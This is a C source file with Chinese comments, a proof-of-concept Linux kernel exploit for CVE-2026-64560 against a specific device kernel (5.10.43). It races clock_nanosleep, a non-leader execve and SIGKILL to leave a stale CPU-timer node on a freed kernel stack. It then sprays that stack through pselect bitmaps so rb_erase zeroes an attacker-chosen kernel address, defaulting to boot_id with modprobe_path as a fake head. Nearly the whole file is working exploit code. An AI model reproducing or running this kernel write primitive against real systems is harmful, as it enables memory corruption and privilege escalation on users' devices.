/*
 * CVE-2026-64560 / NOP-AN00 (5.10.43) — 栈变体，按 work/cve-2026-64560-impl-spec.md
 *
 * 设计要点（全部来自已提交的研究笔记）：
 *   A 线程：clock_nanosleep(CLOCK_PROCESS_CPUTIME_ID, 200 ms CPU)，被 SIGUSR1 打断
 *           ⇒ do_cpu_nanosleep 在**栈上**放一个 struct k_itimer，node 在 T-0x2a0。
 *   B 线程：非 leader execve，被 SIGKILL 打断在 mmap_read_lock_killable
 *           ⇒ de_thread 换 leader，A 被 zap_other_threads 杀掉，A 的栈被释放，
 *             但它的 node 仍挂在 sig->posix_cputimers.bases[2].tqhead 里。
 *   注意：it_value 取很大（200 ms CPU），所以 stale node 的 expires 永远不到期
 *   ⇒ tick 不会处理它 ⇒ **赢了也不会立刻崩**，可以安全地反复尝试。
 *   盖章：新线程 N（希望复用到 A 释放的那条内核栈）调 pselect(nfds=128)，
 *   三个位图正好覆盖 pc / rb_right / rb_left / expires / head。
 *   然后任意 tick：check_process_timers → process_cpu_timer → cpu_timer_dequeue
 *   → timerqueue_del(fake_head, node) → rb_erase ⇒ *(u64 *)T = 0。
 *
 * 用法：t64560stk <slide_hex> [target_off_hex] [fake_off_hex]
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/select.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define KERN_TEXT 0xffffffc010000000ULL
#define OFF_BOOTID 0x3eeac44ULL      /* u8 bootid[16], 0444 可读 */
#define OFF_MODPROBE 0x36d0388ULL    /* char[256]，本机 UMH 死，随便写 */
#define PAGE 4096UL
#define VMA_COUNT 40000
#define LOCKERS 2
#define HAMMER_STACK (256 * 1024)

static uint64_t g_slide, g_target, g_fake;
static pid_t g_tgid;            /* 子进程 C 的 tgid */
static pid_t g_etid;            /* B 的 tid */
static volatile int *g_ham;     /* 共享的停车标志（fork 后仍可写） */
static volatile int g_ham_stop;

static void logf_(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
    fflush(stderr);
}

static void pin_cpu(int c)
{
    cpu_set_t s;
    CPU_ZERO(&s);
    CPU_SET(c % 8, &s);
    sched_setaffinity(0, sizeof(s), &s);
}

/* ---------------- 竞争所需的锁持有者（写锁 44–130ms） ---------------- */
static void *g_frag;
static size_t g_frag_len;

static int locker_fn(void *a)
{
    int prot = PROT_NONE;
    (void)a;
    logf_("  locker entry\n");
    prctl(PR_SET_PDEATHSIG, SIGKILL);
    pin_cpu(1);
    {
        struct timespec t0, t1;
        long rc;
        clock_gettime(CLOCK_MONOTONIC, &t0);
        rc = syscall(SYS_mprotect, g_frag, g_frag_len, PROT_NONE);
        clock_gettime(CLOCK_MONOTONIC, &t1);
        logf_("  locker: mprotect(%lu)=%ld errno=%d in %ldus\n",
              (unsigned long)g_frag_len, rc, rc < 0 ? errno : 0,
              (long)((t1.tv_sec - t0.tv_sec) * 1000000 +
                     (t1.tv_nsec - t0.tv_nsec) / 1000));
        prot = PROT_READ;
        __sync_fetch_and_add((int *)g_ham + 1, 1);   /* 报“已持过锁” */
    }
    while (!g_ham_stop) {
        syscall(SYS_mprotect, g_frag, g_frag_len, prot);
        prot = (prot == PROT_NONE) ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}

static int spawn_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HAMMER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HAMMER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0)
        munmap(st, HAMMER_STACK);
    return p;
}

static int open_frag(unsigned long npages)
{
    size_t len = npages * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "v", 1);
    void *base;
    unsigned long i;
    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
        return -1;
    for (i = 0; i < npages; i++)
        if (mmap((char *)base + i * PAGE, PAGE, PROT_READ,
                 MAP_SHARED | MAP_FIXED, fd, 0) != (char *)base + i * PAGE)
            break;
    close(fd);
    g_frag = base;
    g_frag_len = i * PAGE;
    return (int)i;
}

/* ---------------- A：nanosleep 线程 ---------------- */
static pid_t g_atid;
static void usr1(int s) { (void)s; }

static void *sleep_thread(void *a)
{
    struct timespec ts;
    (void)a;
    pin_cpu(5);
    g_atid = (pid_t)syscall(SYS_gettid);
    ts.tv_sec = 0;
    ts.tv_nsec = 200000000L;      /* 200 ms CPU：永不到期 ⇒ 赢了也不崩 */
    for (;;) {
        int r = syscall(SYS_clock_nanosleep, 2 /*CLOCK_PROCESS_CPUTIME_ID*/,
                        0, &ts, NULL);
        (void)r;                  /* -EINTR 是常态 */
    }
    return NULL;
}

static void *pinger(void *a)
{
    (void)a;
    pin_cpu(6);
    while (!*g_ham) {
        if (g_atid > 0)
            syscall(SYS_tgkill, g_tgid, g_atid, SIGUSR1);
        usleep(500);
    }
    return NULL;
}

/* ---------------- B：非 leader exec ---------------- */
static int g_fd_etid = -1, g_fd_g = -1;

static void *exec_thread(void *a)
{
    char c;
    (void)a;
    pin_cpu(5);
    g_etid = (pid_t)syscall(SYS_gettid);
    if (write(g_fd_etid, &g_etid, sizeof(g_etid)) != sizeof(g_etid))
        _exit(1);
    if (read(g_fd_g, &c, 1) != 1)           /* 等 G */
        _exit(1);
    {
        char *const av[] = { (char *)"t64560stk", (char *)"--execed", NULL };
        execve("/proc/self/exe", av, NULL);
    }
    _exit(0);
}

static void child_main(int etid_fd, int g_fd)
{
    pthread_t th;
    g_tgid = (pid_t)syscall(SYS_gettid);
    {
        int n = open_frag(VMA_COUNT);
        logf_("  child: %d VMAs fragmented (%lu bytes)\n", n,
              (unsigned long)g_frag_len);
        if (n < 256)
            _exit(2);
    }
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_helper(locker_fn) < 0)
            _exit(2);
    g_fd_etid = etid_fd;
    g_fd_g = g_fd;
    if (pthread_create(&th, NULL, sleep_thread, NULL))
        _exit(2);
    if (pthread_create(&th, NULL, pinger, NULL))
        _exit(2);
    if (pthread_create(&th, NULL, exec_thread, NULL))
        _exit(2);
    for (;;)
        pause();
}

/* ---------------- killer（P 侧） ---------------- */
static volatile int g_kill_run;

static void *killer(void *a)
{
    (void)a;
    pin_cpu(2);
    for (;;) {
        if (!g_kill_run)
            return NULL;
        if (syscall(SYS_tgkill, g_tgid, g_etid, 0) < 0 && errno == ESRCH)
            break;
#ifdef __aarch64__
        __asm__ __volatile__("yield" ::: "memory");
#endif
    }
    syscall(SYS_tgkill, g_tgid, g_tgid, SIGKILL);
    return NULL;
}

/* ---------------- 盖章：pselect(128) ---------------- */
static void *stamp_thread(void *a)
{
    static unsigned long zeros[2];
    static unsigned long out[2], ex[2];
    struct timespec t = { 0, 0 };
    (void)a;
    out[0] = (unsigned long)g_target;   /* rb_left  */
    out[1] = 0;                         /* expires  */
    ex[0] = (unsigned long)g_fake;      /* head     */
    ex[1] = 0;
    pin_cpu(5);
    syscall(SYS_pselect6, 128, zeros, out, ex, &t, NULL);
    return NULL;
}

int main(int argc, char **argv)
{
    int pfd[2], p2c[2];
    pid_t c;
    siginfo_t si;
    char g = 'G';

    if (argc > 1 && !strcmp(argv[1], "--execed"))
        _exit(0);
    if (argc < 2) {
        fprintf(stderr, "usage: %s <slide_hex>\n", argv[0]);
        return 2;
    }
    g_slide = strtoull(argv[1], NULL, 0);
    g_target = KERN_TEXT + g_slide +
               (argc > 2 ? strtoull(argv[2], NULL, 0) : OFF_BOOTID);
    g_fake = KERN_TEXT + g_slide +
             (argc > 3 ? strtoull(argv[3], NULL, 0) : OFF_MODPROBE);

    setvbuf(stderr, NULL, _IONBF, 0);
    prctl(PR_SET_THP_DISABLE, 1, 0, 0, 0);
    {
        struct rlimit rl = { RLIM_INFINITY, RLIM_INFINITY };
        setrlimit(RLIMIT_MEMLOCK, &rl);
        setrlimit(RLIMIT_NOFILE, &rl);
        setrlimit(RLIMIT_NPROC, &rl);
    }
    {
        void *sh = mmap(NULL, PAGE, PROT_READ | PROT_WRITE,
                        MAP_SHARED | MAP_ANONYMOUS, -1, 0);
        if (sh == MAP_FAILED)
            return 2;
        g_ham = sh;
        g_ham_stop = 0;
    }
    if (pipe(pfd) || pipe(p2c))
        return 2;

    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = usr1;
    sigaction(SIGUSR1, &sa, NULL);

    logf_("target=%#llx fake=%#llx\n", (unsigned long long)g_target,
          (unsigned long long)g_fake);

    c = fork();
    if (c == 0) {
        close(pfd[0]);
        close(p2c[1]);
        child_main(pfd[1], p2c[0]);
        _exit(0);
    }
    close(pfd[1]);
    close(p2c[0]);
    g_tgid = c;                     /* killer 要用 P 侧的副本 */

    /* 读 B 的 tid */
    if (read(pfd[0], &g_etid, sizeof(g_etid)) != sizeof(g_etid)) {
        logf_("no etid\n");
        kill(c, SIGKILL);
        waitpid(c, NULL, 0);
        return 1;
    }
    logf_("C=%d etid=%d; releasing exec\n", c, g_etid);

    pthread_t kt;
    g_kill_run = 1;
    pthread_create(&kt, NULL, killer, NULL);
    /* 等两个 locker 都真正持过一次写锁，再放 B 去 exec */
    {
        int waited = 0, up = 0;
        while (waited < 2000) {
            up = *((int *)g_ham + 1);
            if (up >= 2)
                break;
            usleep(20000);
            waited += 20;
        }
        logf_("lockers_up=%d after %dms\n", up, waited);
    }
    if (write(p2c[1], &g, 1) != 1)
        logf_("G write failed\n");

    memset(&si, 0, sizeof(si));
    waitid(P_PID, (id_t)c, &si, WEXITED | WNOWAIT);
    g_kill_run = 0;
    pthread_join(kt, NULL);
    logf_("zombie: code=%d status=%d\n", si.si_code, si.si_status);
    if (si.si_code != CLD_KILLED) {
        logf_("no stale node (exec did not fail in the window)\n");
        waitpid(c, NULL, 0);
        return 1;
    }

    /* 赢了：立刻反复盖章（希望新线程复用到 A 释放的内核栈），同时盯 boot_id */
    logf_("stamping (30 threads) ...\n");
    for (int i = 0; i < 30; i++) {
        pthread_t st;
        if (pthread_create(&st, NULL, stamp_thread, NULL) == 0)
            pthread_detach(st);
        usleep(20000);
        {
            char b[64] = { 0 };
            int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY);
            if (fd >= 0) {
                if (read(fd, b, sizeof(b) - 1) > 0)
                    logf_("  boot_id[%d] = %s", i, b);
                close(fd);
            }
        }
    }
    waitpid(c, NULL, 0);
    logf_("done\n");
    return 0;
}
